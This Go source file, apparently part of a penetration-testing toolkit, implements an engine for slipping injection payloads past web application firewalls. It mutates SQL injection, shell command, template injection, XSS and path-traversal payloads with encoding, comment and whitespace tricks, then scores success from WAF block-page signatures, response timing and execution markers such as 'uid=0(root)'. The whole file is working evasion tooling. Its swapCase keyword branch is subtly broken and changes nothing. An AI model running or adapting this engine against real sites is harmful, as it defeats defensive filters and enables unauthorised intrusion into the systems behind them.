// Package bypass 是通用 WAF/过滤器绕过引擎：payload 变异阶梯 + 自适应重放 + 响应差分判定。
//
// 它取代"每个目标现场手搓脚本"：调用方给原始 payload 与注入上下文（Kind），这里产出
// 确定性的变形阶梯；重放由调用方完成（复用任务代理/录制），再用 Judge 对「良性基线」、
// 「明文 payload（已知可能被拦）」和「变体响应」三者做差分。只有拿到执行证据
// （marker 回显 / 明文被拦而变体放行 / 时间显著变长）才判 Passed——状态码或长度漂移
// 只算 Unknown，避免把 WAF 挑战页、500 错误页当成"绕过成功"。
package bypass

import (
	"fmt"
	"strings"
	"time"
)

// Kind 是 payload 的注入上下文。
type Kind string

const (
	SQLi      Kind = "sqli"
	Cmd       Kind = "cmd"
	SSTI      Kind = "ssti"
	XSS       Kind = "xss"
	Traversal Kind = "traversal"
	Generic   Kind = "generic"
)

// Variant 是一条变形后的 payload。
type Variant struct {
	Name    string `json:"name"`
	Payload string `json:"payload"`
}

// Response 是一次 HTTP 观测。
type Response struct {
	Status  int           `json:"status"`
	Body    string        `json:"-"`
	Length  int           `json:"length"`
	Elapsed time.Duration `json:"elapsed_ms"`
	Err     string        `json:"error,omitempty"`
}

// 判定结果。
const (
	Blocked = "blocked"
	Passed  = "passed"
	Unknown = "unknown"
)

// Variants 返回 payload 的变形阶梯（固定顺序、去重）。前几条是"语义不变、只改编码"
// 的低风险变形，后面才是语法级混淆；调用方按顺序重放，命中即可停。
func Variants(payload string, kind Kind) []Variant {
	seen := map[string]bool{payload: true}
	var out []Variant
	add := func(name, s string) {
		if s == "" || seen[s] {
			return
		}
		seen[s] = true
		out = append(out, Variant{Name: name, Payload: s})
	}

	// 通用层：编码类变形对所有上下文都成立。
	add("urlencode", percentEncode(payload, allOf))
	add("double_urlencode", percentEncode(percentEncode(payload, allOf), allOf))
	add("mixed_case", swapCase(payload))

	switch kind {
	case SQLi:
		add("inline_comment", strings.NewReplacer(" ", "/**/", "OR", "O/**/R", "AND", "A/**/N/**/D").Replace(payload))
		add("mysql_version", strings.NewReplacer("OR", "/*!50000OR*/", "AND", "/*!50000AND*/").Replace(payload))
		add("whitespace_tab", strings.ReplaceAll(payload, " ", "%09"))
		add("whitespace_newline", strings.ReplaceAll(payload, " ", "%0A"))
		add("comment_terminator", strings.NewReplacer("--", "#", " ", "%23").Replace(payload))
		add("concat_string", strings.NewReplacer("'1'", "0x31", "'a'", "0x61").Replace(payload))
	case Cmd:
		add("ifs_space", strings.ReplaceAll(payload, " ", "${IFS}"))
		add("tab_space", strings.ReplaceAll(payload, " ", "%09"))
		add("semicolon_newline", strings.ReplaceAll(payload, ";", "%0A"))
		add("backslash_word", strings.NewReplacer("cat", "c\\at", "whoami", "who\\ami", "sh", "s\\h").Replace(payload))
	case SSTI:
		add("hash_brace", strings.NewReplacer("${", "#{").Replace(payload))
		add("star_brace", strings.NewReplacer("${", "*{").Replace(payload))
		add("unicode_brace", strings.ReplaceAll(payload, "${", "%24%7B"))
	case XSS:
		add("svg_event", strings.NewReplacer("<script>", "<svg/onload=", "</script>", ">").Replace(payload))
		add("entity_encode", strings.NewReplacer("<", "&lt;", ">", "&gt;", "\"", "&quot;").Replace(payload))
		add("js_split", strings.NewReplacer("javascript:", "java\nscript:").Replace(payload))
	case Traversal:
		add("double_dot", strings.ReplaceAll(payload, "../", "....//"))
		add("encoded_dot", strings.NewReplacer("../", "..%2f", "..\\", "..%5c").Replace(payload))
		add("overlong", strings.ReplaceAll(payload, "../", "..%c0%af"))
	}
	return out
}

type mode int

const (
	allOf mode = iota
)

// percentEncode 把每个字节编码成 %XX（allOf 模式），用于双重编码阶梯。
func percentEncode(s string, _ mode) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		fmt.Fprintf(&b, "%%%02X", s[i])
	}
	return b.String()
}

// swapCase 只翻转 SQL/命令关键字的字母大小写，其他字符原样。
func swapCase(s string) string {
	keywords := []string{"OR", "AND", "SELECT", "UNION", "WHERE", "FROM", "SLEEP", "CAT", "WHOAMI", "SH", "BASH"}
	out := s
	for _, k := range keywords {
		out = strings.ReplaceAll(out, " "+k+" ", " "+strings.ToUpper(strings.ToLower(k))+" ")
	}
	if out == s { // 没有关键字就整串交替大小写
		var b strings.Builder
		for i := 0; i < len(s); i++ {
			if i%2 == 0 {
				b.WriteByte(byte(strings.ToUpper(string(s[i]))[0]))
			} else {
				b.WriteByte(byte(strings.ToLower(string(s[i]))[0]))
			}
		}
		out = b.String()
	}
	return out
}

// BlockPage 判断响应是否像被 WAF/网关拦截：拦截状态码，或响应体命中拦截页特征。
func BlockPage(r Response) bool {
	switch r.Status {
	case 403, 406, 418, 429, 501, 503:
		return true
	}
	low := strings.ToLower(r.Body)
	for _, sig := range []string{
		"access denied", "request blocked", "request rejected", "web application firewall",
		"cloudflare", "incapsula", "sucuri", "akamai reference", "modsecurity",
		"安全拦截", "拦截", "访问被拒绝", "waf", "challenge-platform",
	} {
		if strings.Contains(low, sig) {
			return true
		}
	}
	return false
}

// Judge 做三方差分：base=同位置良性值，bad=明文 payload，v=变体。
// marker 是执行/回显证据（如 `uid=0(root)`、`alert(1)` 回显、模板求值结果）。
func Judge(base, bad, v Response, marker string) (verdict, reason string, score int) {
	if v.Err != "" || v.Status == 0 {
		return Unknown, "变体请求失败：" + v.Err, 0
	}
	markerHit := marker != "" && strings.Contains(v.Body, marker)
	if BlockPage(v) && !markerHit {
		return Blocked, fmt.Sprintf("变体仍被拦（HTTP %d）", v.Status), 0
	}
	if markerHit {
		return Passed, "命中执行/回显证据：" + marker, 100
	}
	// 明文被拦、变体没被拦：这才算"穿过了过滤器"。
	if BlockPage(bad) {
		return Passed, fmt.Sprintf("明文被拦（HTTP %d），变体放行（HTTP %d）", bad.Status, v.Status), 75
	}
	// 时间型（盲注）：变体显著慢于基线。
	if v.Elapsed >= 4*time.Second && v.Elapsed >= 2*time.Second+base.Elapsed {
		return Passed, fmt.Sprintf("响应显著变慢（%v vs %v），疑似时间型生效", v.Elapsed.Round(time.Millisecond), base.Elapsed.Round(time.Millisecond)), 80
	}
	// 漂移但无执行证据：只记 Unknown，绝不判绕过（旧实现这里会误报）。
	if v.Status != base.Status || absDelta(v.Length, base.Length) > base.Length/5+16 {
		return Unknown, fmt.Sprintf("状态/长度漂移但无执行证据（%d→%d，%dB→%dB）", base.Status, v.Status, base.Length, v.Length), 25
	}
	return Unknown, "与基线无差异", 10
}

func absDelta(a, b int) int {
	if a > b {
		return a - b
	}
	return b - a
}
